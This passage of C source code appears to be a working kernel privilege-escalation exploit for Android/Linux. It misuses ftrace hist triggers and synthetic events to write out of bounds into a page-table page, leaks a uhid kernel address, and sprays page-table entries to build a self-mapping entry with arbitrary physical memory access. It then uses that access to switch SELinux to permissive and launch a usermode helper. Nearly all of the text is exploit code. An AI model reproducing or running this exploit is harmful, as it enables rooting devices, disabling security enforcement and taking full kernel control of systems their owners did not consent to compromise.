    for (int k = 0; k < 16; k++) Vr[k] = 0;
    for (int k = 0; k <= 14; k++) Vr[k] = pa_z | PTE_ZERO_FLAGS;
    Vr[15] = 0;
    pack_ptes(Vr, qr);
    logmsg("repair payload target=%d q0=0x%llx q1=0x%llx q15=0x%llx",
           target, (unsigned long long)qr[0], (unsigned long long)qr[1], (unsigned long long)qr[15]);
    for (int tries = 0; tries < 8; tries++) {
        pin_cpu(g_tcpu);
        int rr = do_round(target, qr, input_buf, "repair");
        if (rr == 0 || rr == -2) {
            pin_cpu(g_rcpu);
            uint64_t nq0 = 0, nq1 = 0;
            int nr0 = read_u64(pg + 4096, &nq0);
            int nr1 = read_u64(pg + 4096 + 8, &nq1);
            ccs_hist_remove();
            logmsg("repair verify try=%d rr=%d neighbour q0=0x%llx(r=%d) q1=0x%llx(r=%d) (expect PTE_zero/PTE_zero)",
                   tries, rr, (unsigned long long)nq0, nr0, (unsigned long long)nq1, nr1);
            if (nr0 == 0 && nr1 == 0 && nq0 == PTE_ZERO && nq1 == PTE_ZERO) {
                check(1, "post_repair_neighbour_zero");
                return 0;
            }
        } else {
            logmsg("repair attempt %d: do_round rc=%d (no trigger fired), retry", tries, rr);
        }
    }
    check(0, "post_repair_neighbour_zero");
    return -1;
}

/* Walk the task list backwards from init_task.tasks.prev (most recent tasks
 * are at the tail) to find our own task_struct by comm == "bpfprobe". */
static uint64_t find_our_task(uint64_t init_task_rt) {
    uint64_t head = init_task_rt + 0x648;
    uint64_t node = 0;
    if (read_u64(head + 8, &node) != 0) return 0;
    for (int i = 0; i < 4000; i++) {
        if (node == head) break;
        if ((node >> 48) != 0xffff || (node & 7)) break;
        uint64_t task = node - 0x648;
        char comm[32];
        int cn = synth_read(task + 0x918, (uint8_t *)comm, sizeof(comm) - 1);
        if (cn > 0) {
            comm[cn] = 0;
            if (strcmp(comm, "bpfprobe") == 0) return task;
        }
        uint64_t prev = 0;
        if (read_u64(node + 8, &prev) != 0) break;
        node = prev;
    }
    return 0;
}
static uint64_t read_cap_field(const char *name) {
    char buf[4096];
    if (read_file("/proc/self/status", buf, sizeof(buf)) < 0) return 0;
    char pat[32];
    snprintf(pat, sizeof(pat), "%s:", name);
    char *p = strstr(buf, pat);
    if (!p) return 0;
    return strtoull(p + strlen(pat), NULL, 16);
}

/* A4 self-map main (spliced into selfmap769c.c) */
/* ---------------- A5: 32-field full-page PTE overwrite ---------------- */
static char g_a5_tb[4096];

static int round32(int target, uint64_t input_buf, const uint64_t *q, int nq, const char *label) {
    ccs_hist_remove();
    for (int attempt = 0; attempt < 3; attempt++) {
        ccs_hist_remove();
        snprintf(g_meas_hist, sizeof(g_meas_hist),
                 "hist:keys=size.hex if common_pid == %d && member == 1", g_pid);
        if (write_append(TRIG, g_meas_hist) != 0) return -1;
        g_meas_hist_added = 1;
        if (fault_page() != 0) return -1;
        uint64_t S_m = parse_hist_size_max();
        {
            char s[300];
            snprintf(s, sizeof(s), "!%s", g_meas_hist);
            write_append(TRIG, s);
            g_meas_hist_added = 0;
        }
        if (S_m == 0) { logmsg("%s: measure failed", label); return -1; }
        uint64_t S_next = S_m + 0x1000;
        int pos = snprintf(g_expl_hist, sizeof(g_expl_hist), "hist:keys=common_pid");
        for (int k = 0; k < 16; k++) {
            uint64_t CONST = (input_buf + (uint64_t)k * 128ULL) - S_next;
            pos += snprintf(g_expl_hist + pos, sizeof(g_expl_hist) - pos, ":v%d=size+0x%llx",
                            k, (unsigned long long)CONST);
        }
        pos += snprintf(g_expl_hist + pos, sizeof(g_expl_hist) - pos, ":onmatch(kmem.rss_stat).ev32(");
        for (int i = 0; i < 32; i++)
            pos += snprintf(g_expl_hist + pos, sizeof(g_expl_hist) - pos, "%s$v%d", i ? "," : "", i % 16);
        pos += snprintf(g_expl_hist + pos, sizeof(g_expl_hist) - pos,
                        ") if common_pid == %d && member == 1 && size == 0x%llx",
                        g_pid, (unsigned long long)S_next);
        logmsg("%s: attempt %d S_m=0x%llx S_next=0x%llx hist_len=%d",
               label, attempt, (unsigned long long)S_m, (unsigned long long)S_next, pos);
        if (write_append(TRIG, g_expl_hist) != 0) { logmsg("%s: arm hist failed", label); return -1; }
        g_expl_hist_added = 1;
        {
            read_file(TRIG, g_a5_tb, sizeof(g_a5_tb));
            if (!strstr(g_a5_tb, ".ev32($v0")) { logmsg("%s: hist not registered: [%s]", label, g_a5_tb); return -1; }
        }
        /* payload into uhid input_buf (16 blocks x 128B = 2048B) */
        errno = 0;
        ssize_t wn = write(g_uhid_fd, q, (size_t)nq * 8);
        int we = errno;
        if (!(wn == -1 && we == EOPNOTSUPP)) {
            logmsg("%s: uhid write rc=%zd errno=%d (%s)", label, wn, we, strerror(we));
            return -1;
        }
        /* reset ring and pad: pages p<target full (4080), target page T=3808 (32*116+96) */
        if (reset_trace() != 0) return -1;
        if (tracing_set(1) != 0) return -1;
        long exp_e = 0, exp_b = 0;
        int padfail = 0;
        for (int p = 0; p < target && !padfail; p++) {
            for (int k = 0; k < 34 && !padfail; k++) if (pad_write(94) != 0) padfail = 1;
            if (!padfail) { if (pad_write(110) != 0) padfail = 1; }
            exp_e += 35; exp_b += 4080;
        }
        for (int k = 0; k < 32 && !padfail; k++) if (pad_write(94) != 0) padfail = 1;
        if (!padfail) { if (pad_write(74) != 0) padfail = 1; }
        exp_e += 33; exp_b += 3808;
        if (padfail) { tracing_set(0); logmsg("%s: padding failed", label); return -1; }
        if (tracing_set(0) != 0) return -1;
        long e = -1, b = -1;
        read_stats(&e, &b);
        logmsg("%s: pre-trigger stats %ld/%ld (expect %ld/%ld)", label, e, b, exp_e, exp_b);
        if (!(e == exp_e && b == exp_b)) {
            char s[2200];
            snprintf(s, sizeof(s), "!%s", g_expl_hist);
            write_append(TRIG, s);
            g_expl_hist_added = 0;
            logmsg("%s: pre-trigger mismatch, retry", label);
            continue;
        }
        if (tracing_set(1) != 0) return -1;
        if (fault_page() != 0) { tracing_set(0); return -1; }
        tracing_set(0);
        long e2 = -1, b2 = -1;
        read_stats(&e2, &b2);
        logmsg("%s: post-trigger stats %ld/%ld (expect %ld/%ld)", label, e2, b2, exp_e + 1, exp_b + 272);
        {
            char s[2200];
            snprintf(s, sizeof(s), "!%s", g_expl_hist);
            write_append(TRIG, s);
            g_expl_hist_added = 0;
        }
        if (e2 == exp_e + 1 && b2 == exp_b + 272) return 0;
        if (e2 == exp_e && b2 == exp_b) { logmsg("%s: no synth event (size mismatch), retry", label); continue; }
        logmsg("%s: unexpected post-trigger stats -> trigger fired with extra events, OOB may have happened", label);
        return -2;
    }
    return -1;
}


int main(int argc, char **argv) {
    int spray_n = 3968;
    int spray_b = 8;
    if (argc > 1) g_slide = strtoull(argv[1], NULL, 0);
    if (argc > 2) spray_n = atoi(argv[2]);
    if (argc > 3) g_rcpu = atoi(argv[3]);
    if (argc > 4) g_pa_base = strtoull(argv[4], NULL, 0);
    if (argc > 5) spray_b = atoi(argv[5]);
    int grow_kb = 1020;   /* 256 pages: ~99%+ attempt0 with chunked early-exit walk */
    if (argc > 6) grow_kb = atoi(argv[6]);
    { const char *tc = getenv("TCPU"); if (tc) g_tcpu = atoi(tc); }
    g_pid = (int)syscall(SYS_gettid);
    prctl(PR_SET_NAME, "bpfprobe", 0, 0, 0);
    logmsg("A5 start tid=%d uid=%d slide=0x%llx pa_base=0x%llx spray=%d spray_b=%d target_cpu=%d read_cpu=%d",
           g_pid, (int)getuid(), (unsigned long long)g_slide, (unsigned long long)g_pa_base,
           spray_n, spray_b, g_tcpu, g_rcpu);
    keeper_start();
    if (precheck() != 0) { logmsg("ABORT precheck"); keeper_release(); return 2; }
    {
        long work_kb = g_orig_buf_kb >= 4000 ? g_orig_buf_kb : 16387;
        long orig_pages = work_kb * 1024 / 4080;
        if (orig_pages < spray_n + 8) {
            logmsg("ABORT: ring too small for spray arithmetic (orig_pages=%ld, spray_n=%d; need >= spray_n+8)",
                   orig_pages, spray_n);
            return 2;
        }
    }
    if (pin_cpu(g_tcpu) != 0) { logmsg("ABORT pin"); return 2; }
    if (pool_init() != 0) { logmsg("ABORT pool"); return 2; }
    memset(g_mbuf, 'A', sizeof(g_mbuf));
    memset(g_meas_hist, 0, sizeof(g_meas_hist));
    memset(g_expl_hist, 0, sizeof(g_expl_hist));
    memset(g_a5_tb, 0, sizeof(g_a5_tb));
    touch_stack(16);
    g_marker_fd = open(TR "/trace_marker", O_WRONLY);
    if (g_marker_fd < 0) { logmsg("ABORT marker: %s", strerror(errno)); return 2; }
    g_on_fd = open(TRACING_ON, O_WRONLY);
    if (g_on_fd < 0) { logmsg("ABORT tracing_on fd: %s", strerror(errno)); return 2; }
    {
        char p[128];
        snprintf(p, sizeof(p), TR "/per_cpu/cpu%d/stats", g_tcpu);
        g_stats_fd = open(p, O_RDONLY);
        if (g_stats_fd < 0) { logmsg("ABORT stats: %s", strerror(errno)); return 2; }
    }
    { long te = 0, tb2 = 0; read_stats(&te, &tb2); }
    (void)parse_hist_size_max();

    /* Phase 0: uhid leak */
    uint64_t input_buf = 0, obj = 0;
    int kmalloc_was_enabled = 0;
    {
        char eb[32];
        if (read_file(TR "/events/kmem/kmalloc/enable", eb, sizeof(eb)) > 0)
            kmalloc_was_enabled = atoi(eb) != 0;
    }
    logmsg("phase0: uhid kmalloc leak (kmalloc enable was %d)", kmalloc_was_enabled);
    reset_trace();
    if (write_append(TRIG, "enable_event:kmem:kmalloc") != 0) { logmsg("ABORT kmalloc enable"); cleanup(); return 3; }
    fault_page();
    if (leak_uhid_addr(&input_buf, &obj) != 0) { logmsg("ABORT leak"); disable_kmalloc_event(); if (kmalloc_was_enabled) write_plain(TR "/events/kmem/kmalloc/enable", "1"); cleanup(); return 3; }
    logmsg("uhid obj=0x%llx input_buf=0x%llx", (unsigned long long)obj, (unsigned long long)input_buf);
    keeper_hold_fd(g_uhid_fd);
    check((input_buf >> 48) == 0xffff, "uhid_input_buf_kernel_ptr");
    disable_kmalloc_event();
    if (kmalloc_was_enabled) {
        write_plain(TR "/events/kmem/kmalloc/enable", "1");
        logmsg("kmalloc enable restored to 1");
    }

    /* Phase 1: read primitive cc_s */
    if (write_append(SYNTH, "cc_s char[] s") != 0) { logmsg("ABORT cc_s"); cleanup(); return 3; }
    g_ccs_synth = 1;
    if (write_append(TRIG, "enable_event:synthetic:cc_s") != 0) { logmsg("ABORT ccs enable"); cleanup(); return 3; }
    g_ccs_enable = 1;
    fault_page();
    logmsg("cc_s ready"); tmark("cc_s_ready");
    if (kb_init() != 0) { logmsg("ABORT kb_init"); cleanup(); return 3; } tmark("kb_init");

    /* Phase 2: shrink + all-CPU spray + grow */
    if (write_plain(TR "/buffer_size_kb", "7") != 0) { logmsg("ABORT shrink"); cleanup(); return 5; }
    {
        char cur[64]; read_file(TR "/buffer_size_kb", cur, sizeof(cur));
        logmsg("shrink: buffer_size_kb=%s", cur);
        check(atoi(cur) == 7, "shrink_to_2_pages"); tmark("shrink");
    }
    pin_cpu(g_tcpu);
    {
        char gkb[16]; snprintf(gkb, sizeof(gkb), "%d", grow_kb);
        if (write_plain(TR "/buffer_size_kb", gkb) != 0) { logmsg("ABORT grow"); cleanup(); return 5; }
    }
    {
        char cur[64]; read_file(TR "/buffer_size_kb", cur, sizeof(cur));
        logmsg("grow: buffer_size_kb=%s", cur);
        check(atoi(cur) >= grow_kb && atoi(cur) <= grow_kb + 8, "grow_kb_set"); tmark("grow");
    }
    if (spray_b > 0) {
        pin_cpu(g_tcpu);
        uint8_t *sb = spray_pte_pages(spray_b, "B");
        if (sb) { g_spray_b = sb; g_spray_b_n = spray_b; gmap_add(sb, spray_b); }
    }
    tmark("sprayB_done");
    for (int c = 0; c < 8; c++) {
        pin_cpu(c);
        uint8_t *sb = spray_pte_pages(spray_n, "A");
        if (sb == NULL) { logmsg("ABORT spray cpu%d", c); cleanup(); return 5; }
        g_spray[c] = sb;
        g_spray_regions[c] = spray_n;
        gmap_add(sb, spray_n);
    }
    tmark("sprayA_done");

    /* Phase 3: verify neighbour via 99163 (batched cc_b reads where profitable) */
    pin_cpu(g_rcpu);
    uint64_t global_trace_rt = 0xffffffc0827a4f38ULL + g_slide;
    uint64_t kv_addr = 0xffffffc081a77000ULL + g_slide;
    uint64_t p = 0, tr_buf = 0, buffers = 0, cpu_buf = 0, kv = 0, ko = 0;
    {
        uint64_t ra[3] = { global_trace_rt + 0x20, kv_addr, kv_addr + 8 };
        uint64_t rv[3] = { 0, 0, 0 };
        int rc = kb_read_u64s(ra, rv, 3);
        if (rc != 0 || (rv[0] >> 48) != 0xffff) { logmsg("ABORT trace_buffer rc=%d", rc); cleanup(); return 4; }
        p = rv[0]; kv = rv[1]; ko = rv[2];
    }
    tmark("p3_kv");
    tr_buf = p;
    if (read_u64(tr_buf + 0x48, &p) != 0) { logmsg("ABORT buffers"); cleanup(); return 4; }
    buffers = p;
    if (read_u64(buffers + (uint64_t)g_tcpu * 8, &p) != 0 || (p >> 48) != 0xffff) { logmsg("ABORT cpu_buffer"); cleanup(); return 4; }
    cpu_buf = p;
    tmark("p3_cpubuf");
    {
        logmsg("kimage_vaddr=0x%llx kimage_voffset=0x%llx", (unsigned long long)kv, (unsigned long long)ko);
        uint64_t slide2 = kv - 0xffffffc080000000ULL;
        uint64_t pab = kv - ko;
        logmsg("derived slide=0x%llx pa_base=0x%llx (args 0x%llx/0x%llx)",
               (unsigned long long)slide2, (unsigned long long)pab,
               (unsigned long long)g_slide, (unsigned long long)g_pa_base);
        check(slide2 == g_slide, "slide_matches");
        check(pab == g_pa_base, "pa_base_matches");
        if (slide2 != g_slide || pab != g_pa_base) { cleanup(); return 4; }
    }
    uint64_t pte_zero = (g_pa_base + OFF_PA_Z) | PTE_ZERO_FLAGS;
    logmsg("pte_zero=0x%llx", (unsigned long long)pte_zero);
    uint64_t nr_pages = 0;
    enum { MAXP = 256 };
    int np = 0;
    uint64_t bp[MAXP], pg[MAXP];
    int good[MAXP];
    int target = -1;
    for (int attempt = 0; attempt < 8 && target < 0; attempt++) {
        if (attempt > 0) {
            if (grow_kb >= 128) {
                /* big ring: shrink back to 2 pages and grow again; the attempt-0
                 * PTE spray stays mapped, only spray_b is repeated on g_tcpu */
                pin_cpu(g_tcpu);
                write_plain(TR "/buffer_size_kb", "7");
                pin_cpu(g_tcpu);
                char gkb[16]; snprintf(gkb, sizeof(gkb), "%d", grow_kb);
                write_plain(TR "/buffer_size_kb", gkb);
                if (spray_b > 0) {
                    uint8_t *sb3 = spray_pte_pages(spray_b, "B");
                    if (sb3) { g_spray_b = sb3; g_spray_b_n = spray_b; gmap_add(sb3, spray_b); }
                }
                pin_cpu(g_rcpu);
                logmsg("phase3 retry attempt=%d (shrink+grow+spray_b)", attempt);
            } else {
                /* small ring: replicate attempt 0 (shrink, 8-CPU respray, grow, spray_b) */
                pin_cpu(g_tcpu);
                write_plain(TR "/buffer_size_kb", "7");
                pin_cpu(g_tcpu);
                char gkb[16]; snprintf(gkb, sizeof(gkb), "%d", grow_kb);
                write_plain(TR "/buffer_size_kb", gkb);
                if (spray_b > 0) {
                    uint8_t *sb3 = spray_pte_pages(spray_b, "B");
                    if (sb3) { g_spray_b = sb3; g_spray_b_n = spray_b; gmap_add(sb3, spray_b); }
                }
                for (int c = 0; c < 8; c++) {
                    pin_cpu(c);
                    uint8_t *sb2 = spray_pte_pages(spray_n, "R");
                    if (sb2) gmap_add(sb2, spray_n);
                }
                pin_cpu(g_rcpu);
                logmsg("phase3 retry attempt=%d (full respray)", attempt);
            }
        }
        nr_pages = (uint64_t)((grow_kb * 1024 + 4079) / 4080);
        logmsg("nr_pages~%llu (grow_kb=%d attempt=%d)", (unsigned long long)nr_pages, grow_kb, attempt);
        check(nr_pages >= 3, "nr_pages_ge3");
        np = (int)(nr_pages > MAXP ? MAXP : nr_pages);
        memset(bp, 0, sizeof(bp)); memset(pg, 0, sizeof(pg)); memset(good, 0, sizeof(good));
        read_u64(cpu_buf + 0x38, &bp[0]);
        {
            /* Walk the bpage list in chunks of CH and sig-check each chunk as
             * soon as it is walked; stop at the first chunk containing a good
             * page.  Good pages are spread uniformly over the ring, so this
             * cuts the average number of sequential 99163 reads (the dominant
             * cost) by ~2-3x while keeping the same hit probability. */
            enum { CH = 16 };
            uint8_t hi_exp = (uint8_t)((pte_zero >> 56) & 0xff);
            uint32_t lo6 = (uint32_t)(pte_zero & 0xffffffffULL);
            int nwalked = 0;
            for (int c0 = 0; c0 < np && target < 0; c0 += CH) {
                int c1 = c0 + CH > np ? np : c0 + CH;
                for (int i = c0; i < c1; i++) {
                    if (i == 0) continue;
                    uint64_t nx = 0;
                    if (bp[i-1] && (bp[i-1] >> 48) == 0xffff) { read_u64(bp[i-1] + 0x00, &nx); bp[i] = nx & ~3ULL; }
                }
                if (c0 == 0) tmark("p3_bpwalk");
                {
                    int cnt = c1 - c0;
                    uint64_t ra[32]; uint64_t rv[32];
                    for (int i = 0; i < cnt; i++) { ra[i] = bp[c0 + i] + 0x38; rv[i] = 0; }
                    kb_read_u64s(ra, rv, cnt);
                    for (int i = 0; i < cnt; i++) pg[c0 + i] = rv[i];
                }
                if (c0 == 0) tmark("p3_pg");
                /* 1 slot per page (16 pages per batch): low 4 bytes of PTE[0]
                 * must equal pte_zero's low 4 bytes with string length 4 (the
                 * NUL at byte 4); confirm the top byte at +7 only for the
                 * matching candidates (1 extra batch, usually empty). */
                {
                    uint64_t ra[16]; uint8_t out[16][16]; int olen[16]; int nreq = 0; int ci[16];
                    for (int i = c0; i < c1 && nreq < 16; i++) {
                        if (!bp[i] || (bp[i] >> 48) != 0xffff || pg[i] < 0xffffff8000000000ULL || pg[i] >= 0xffffffc000000000ULL) continue;
                        ci[nreq] = i; ra[nreq++] = pg[i] + 4096;
                    }
                    if (nreq > 0) {
                        int rc = kb_read_raw_adapt(ra, nreq, out, olen);
                        if (rc != 0) { logmsg("sig batch failed rc=%d", rc); }
                        else {
                            int cand[16], nc = 0;
                            for (int k = 0; k < nreq; k++) {
                                if (olen[k] == 4 && memcmp(out[k], &lo6, 4) == 0) cand[nc++] = k;
                            }
                            if (nc > 0) {
                                uint64_t ra2[16]; uint8_t out2[16][16]; int olen2[16];
                                for (int k = 0; k < nc; k++) ra2[k] = ra[cand[k]] + 7;
                                int rc2 = kb_read_raw_adapt(ra2, nc, out2, olen2);
                                if (rc2 == 0) {
                                    for (int k = 0; k < nc; k++)
                                        good[ci[cand[k]]] = (olen2[k] >= 1 && out2[k][0] == hi_exp);
                                } else {
                                    logmsg("sig confirm batch failed rc=%d", rc2);
                                }
                            }
                        }
                    }
                }
                if (c0 == 0) tmark("p3_sig");
                nwalked = c1;
                for (int i = c1 - 1; i >= c0; i--) if (good[i]) { target = i; break; }
                if (target >= 0) break;
            }
            for (int i = 0; i < nwalked; i++) logmsg("ring[%d] pg=0x%llx good=%d", i, (unsigned long long)pg[i], good[i]);
        }
        logmsg("VERIFY attempt=%d target_idx=%d (np=%d)", attempt, target, np);
    }
    tmark("phase3_done");
    g_pg[0] = pg[0]; g_pg[1] = pg[1]; g_pg[2] = pg[2];
    check(target >= 0, "target_neighbour_is_our_pte_page");
    if (target < 0) { cleanup(); logmsg("RESULT fail_count=%d", g_fail); return 1; }

    /* Phase 4: ev32 synth (32 long[] fields) */
    ccs_hist_remove();
    pin_cpu(g_tcpu);
    {
        char def[1024];
        int pos = snprintf(def, sizeof(def), "ev32 long[] f0");
        for (int i = 1; i < 32; i++)
            pos += snprintf(def + pos, sizeof(def) - pos, ";long[] f%d", i);
        if (write_append(SYNTH, def) != 0) { logmsg("ABORT ev32"); cleanup(); return 6; }
    }
    snprintf(g_syn_name, sizeof(g_syn_name), "ev32");
    g_syn_created = 1;
    if (write_append(TRIG, "enable_event:synthetic:ev32") != 0) { logmsg("ABORT ev32 enable"); cleanup(); return 6; }
    g_syn_enable = 1;
    fault_page();
    logmsg("ev32 ready (32 fields)");

    /* Phase 4b: payload: 16 blocks x 16 qwords; q0 = 0xffffffff (wrap, H=0);
     * PTE[17] = PA_pte|PTE_FLAGS_N (self-map); PTE[44]/PTE[300] = PA_uhid|PTE_FLAGS_N */
    uint64_t pa_ring = pg[target] - 0xffffff8000000000ULL;
    uint64_t pa_pte = pa_ring + 0x1000ULL;
    uint64_t pa_uhid = (obj & ~0xfffULL) - 0xffffff8000000000ULL;
    logmsg("A5: PA_ring=0x%llx PA_pte=0x%llx PA_uhid=0x%llx PTE_FLAGS_N=0x%llx",
           (unsigned long long)pa_ring, (unsigned long long)pa_pte,
           (unsigned long long)pa_uhid, (unsigned long long)PTE_FLAGS_N);
    uint64_t q[256];
    for (int k = 0; k < 16; k++) {
        q[16*k] = 0x00000000ffffffffULL;   /* wrap: low32 = 0xffffffff, H = 0 */
        for (int j = 1; j < 16; j++) q[16*k + j] = pte_zero;
    }
    q[16*1 + 1] = pa_pte | PTE_FLAGS_N;    /* PTE[17] self-map */
    q[16*2 + 12] = pa_uhid | PTE_FLAGS_N;  /* PTE[44] and PTE[300] -> uhid page */
    logmsg("A5 payload q0=0x%llx q17=0x%llx q44=0x%llx q255=0x%llx",
           (unsigned long long)q[0], (unsigned long long)q[17],
           (unsigned long long)q[44], (unsigned long long)q[255]);

    /* Phase 5: full-page OOB round (T=3808, copy 4096B at neighbour offset 0) */
    logmsg("phase5: round32 target=%d", target);
    int r1 = round32(target, input_buf, q, 256, "round32");
    if (r1 != 0 && r1 != -2) {
        logmsg("round32 failed before trigger (no OOB write happened); abort");
        cleanup();
        logmsg("RESULT fail_count=%d", g_fail);
        return 7;
    }
    if (r1 == -2) { logmsg("round32 ambiguous: extra events/time-extend in window -> OOB may have happened"); check(0, "round32_oob_stats"); }
    else check(1, "round32_oob_stats");
    tmark("round32_done");

    /* Phase 6: scan all our spray mappings for the corrupted PTE page */
    uint8_t *region = NULL;
    for (int m = 0; m < g_maps_cnt && !region; m++) {
        for (int i = 0; i < g_maps_n[m]; i++) {
            uint8_t *r = g_maps_base[m] + (size_t)i * (2u << 20);
            uint64_t v = *(volatile uint64_t *)(r + 0x11000);
            if (v == 0xffffffffULL) {
                region = r;
                logmsg("FOUND self-map region map=%d idx=%d base=%p pte0=0x%llx", m, i, (void *)r, (unsigned long long)v);
                break;
            }
        }
    }
    check(region != NULL, "selfmap_region_found_32"); tmark("scan_found");
    if (!region) {
        logmsg("no self-map hit; inspecting neighbour PTE via 99163");
        pin_cpu(g_rcpu);
        uint64_t n0 = 0, n1 = 0, n16 = 0, n17 = 0;
        int rn0 = read_u64(pg[target] + 4096 + 0*8, &n0);
        int rn1 = read_u64(pg[target] + 4096 + 1*8, &n1);
        int rn16 = read_u64(pg[target] + 4096 + 16*8, &n16);
        int rn17 = read_u64(pg[target] + 4096 + 17*8, &n17);
        ccs_hist_remove();
        logmsg("neighbour PTE[0]=0x%llx PTE[1]=0x%llx PTE[16]=0x%llx PTE[17]=0x%llx (rc=%d%d%d%d)",
               (unsigned long long)n0, (unsigned long long)n1, (unsigned long long)n16,
               (unsigned long long)n17, rn0, rn1, rn16, rn17);
        int uncorrupted = (rn0 == 0 && rn1 == 0 && rn16 == 0 && rn17 == 0 &&
                           n0 == pte_zero && n1 == pte_zero && n16 == 0 && n17 == 0);
        if (uncorrupted) {
            logmsg("neighbour uncorrupted -> no OOB happened; safe abort");
            check(0, "neighbour_uncorrupted_abort");
            cleanup();
            logmsg("RESULT fail_count=%d", g_fail);
            return 8;
        }
        logmsg("neighbour corrupted without self-map -> halting without exit to avoid zap of bad PTEs");
        check(0, "selfmap_region_found_32_repair");
        pause_retain("selfmap_region_not_found_after_oob");
    }

    /* Phase 7: verify full-page PTE view via self-map */
    logmsg("phase7: verify PTE page via self-map at %p", (void *)(region + 0x11000));
    volatile uint64_t *pte = (volatile uint64_t *)(region + 0x11000);
    uint64_t e0 = pte[0], e1 = pte[1], e15 = pte[15], e16 = pte[16], e17 = pte[17], e18 = pte[18];
    uint64_t e44 = pte[44], e256 = pte[256], e300 = pte[300], e511 = pte[511];
    logmsg("selfmap: PTE[0]=0x%llx [1]=0x%llx [15]=0x%llx [16]=0x%llx [17]=0x%llx [18]=0x%llx [44]=0x%llx [256]=0x%llx [300]=0x%llx [511]=0x%llx",
           (unsigned long long)e0, (unsigned long long)e1, (unsigned long long)e15,
           (unsigned long long)e16, (unsigned long long)e17, (unsigned long long)e18,
           (unsigned long long)e44, (unsigned long long)e256, (unsigned long long)e300,
           (unsigned long long)e511);
    check(e0 == 0xffffffffULL && e1 == pte_zero && e15 == pte_zero && e16 == 0xffffffffULL &&
          e17 == (pa_pte | PTE_FLAGS_N) && e18 == pte_zero && e44 == (pa_uhid | PTE_FLAGS_N) &&
          e256 == 0xffffffffULL && e300 == (pa_uhid | PTE_FLAGS_N) && e511 == pte_zero,
          "selfmap_full_page_verified");

    /* Phase 8: persistent arbitrary mapping via PTE[44]/PTE[300] -> uhid page */
    {
        uint64_t u0 = *(volatile uint64_t *)(region + 300 * 0x1000 + 0x48);
        uint64_t u1 = *(volatile uint64_t *)(region + 44 * 0x1000 + 0x48);
        logmsg("mapped reads: PTE[300]->uhid+0x48=0x%llx PTE[44]->uhid+0x48=0x%llx (expect q0=0x%llx)",
               (unsigned long long)u0, (unsigned long long)u1, (unsigned long long)q[0]);
        check(u0 == q[0] && u1 == q[0], "selfmap_arbitrary_pa_mapping");
    }
    if (getenv("SELINUX_DEC_TEST")) {
        /* Single -1 write test: mirrors sock_rmem_free's atomic_sub(1) on the
         * 32-bit word holding selinux_state.enforcing (0x101 -> 0x100: byte0
         * enforcing 1->0, byte1 initialized stays 1).  Opens the permissive
         * window with ONE decrement, then restores the word. */
        volatile uint8_t *ef = umh_enf_byte(pte, region, g_pa_base, PTE_FLAGS_N, 200);
        volatile uint32_t *w = (volatile uint32_t *)((uintptr_t)ef & ~(uintptr_t)3);
        uint32_t before = *w;
        long ev0 = -1, ev1 = -1, ev2 = -1;
        kg_read_int_file("/sys/fs/selinux/enforce", &ev0);
        __atomic_fetch_sub(w, 1, __ATOMIC_RELAXED);   /* one 32-bit -1 (ldaddal) */
        kg_dsb_ish();
        uint32_t after = *w;
        kg_read_int_file("/sys/fs/selinux/enforce", &ev1);
        logmsg("SELINUX_DEC_TEST word before=0x%x enforce=%ld -> after=0x%x enforce=%ld",
               before, ev0, after, ev1);
        __atomic_store_n(w, before, __ATOMIC_RELAXED);
        kg_dsb_ish();
        kg_read_int_file("/sys/fs/selinux/enforce", &ev2);
        logmsg("SELINUX_DEC_TEST restored word=0x%x enforce=%ld", before, ev2);
        /* word layout: byte0 enforcing, byte1 initialized, bytes2+ policycap[];
         * before 0x01010101 -> after 0x01010100 (only byte0 changes). */
        check((before & 0xffu) == 1u && after == before - 1u && (after & 0xffu) == 0u &&
              ev0 == 1 && ev1 == 0 && ev2 == 1,
              "selinux_single_dec_permissive");
        pte[200] = 0; kg_dsb_ish(); kg_isb();
    }
    if (getenv("KSU_UMH_TEST")) {
        const char *uh = getenv("KSU_UMH_HELPER");
        const char *um = getenv("KSU_UMH_MARKER");
        volatile uint8_t *ef = umh_enf_byte(pte, region, g_pa_base, PTE_FLAGS_N, 200);
        logmsg("UMH enforce before=%u", (unsigned)*ef);
        *ef = 0; kg_dsb_ish();
        { long ev = -1; kg_read_int_file("/sys/fs/selinux/enforce", &ev); logmsg("UMH enforce set 0 readback=%ld", ev); }
        const char *ud = getenv("KSU_UMH_DONE");
        int ur = ksu_umh_trigger(pte, region, obj, g_slide, PTE_FLAGS_N,
                                 (uh && *uh) ? uh : "/data/local/tmp/umh_test_helper",
                                 (um && *um) ? um : "/data/local/tmp/umh_test_marker.txt",
                                 (ud && *ud) ? ud : "UMH_TEST_DONE",
                                 30000, "TEST");
        *ef = 1; kg_dsb_ish();
        { long ev = -1; kg_read_int_file("/sys/fs/selinux/enforce", &ev); logmsg("UMH enforce restored 1 readback=%ld", ev); }
        pte[200] = 0; kg_dsb_ish(); kg_isb();
        logmsg("UMH test result=%d", ur);
        check(ur == 0, "umh_trigger_test");
    }
    if (getenv("KSU_GATE")) {
        kg_umh_obj = obj;
        int kgf = ksu_gate_selfmap_run(pte, region, 100, 200, g_pa_base, g_slide, PTE_FLAGS_N, "L3");
        check(kgf == 0, "ksu_gate_all"); tmark("gate_done");
    }

    /* Phase 9: repair via self-map: PTE_zero to all 512 entries, PTE[17] last */
    logmsg("phase9: self-map repair (512 entries -> PTE_zero, PTE[17] last)");
    for (int k = 0; k < 512; k++) {
        if (k == 17) continue;
        pte[k] = pte_zero;
    }
    DSB_ISH();
    pte[17] = pte_zero;
    DSB_ISH();
    logmsg("self-map repair stores done");

    /* Phase 10: 99163 readback of neighbour PTE page (batched, 2 slots/entry) */
    logmsg("phase10: 99163 readback");
    pin_cpu(g_rcpu);
    static const int chk[9] = { 0, 1, 16, 17, 18, 44, 256, 300, 510 };
    int rb_ok = 1;
    {
        uint32_t lo_exp = (uint32_t)(pte_zero & 0xffffffffULL);
        uint8_t hi_exp = (uint8_t)((pte_zero >> 56) & 0xff);
        for (int b = 0; b < 2; b++) {
            int i0 = b == 0 ? 0 : 8;
            int cnt = b == 0 ? 8 : 1;
            uint64_t ra[16]; uint8_t out[16][16]; int olen[16]; int nreq = 0;
            for (int i = i0; i < i0 + cnt; i++) {
                uint64_t a = pg[target] + 4096 + (uint64_t)chk[i] * 8;
                ra[nreq++] = a; ra[nreq++] = a + 7;
            }
            int rc = -1; int okall = 0;
            for (int tr = 0; tr < 3 && !okall; tr++) {
                rc = kb_read_raw_adapt(ra, nreq, out, olen);
                okall = (rc == 0);
                if (okall) for (int k = 0; k < cnt; k++)
                    if (olen[2*k] < 0 || olen[2*k+1] < 0) okall = 0;
            }
            for (int k = 0; k < cnt; k++) {
                int i = i0 + k;
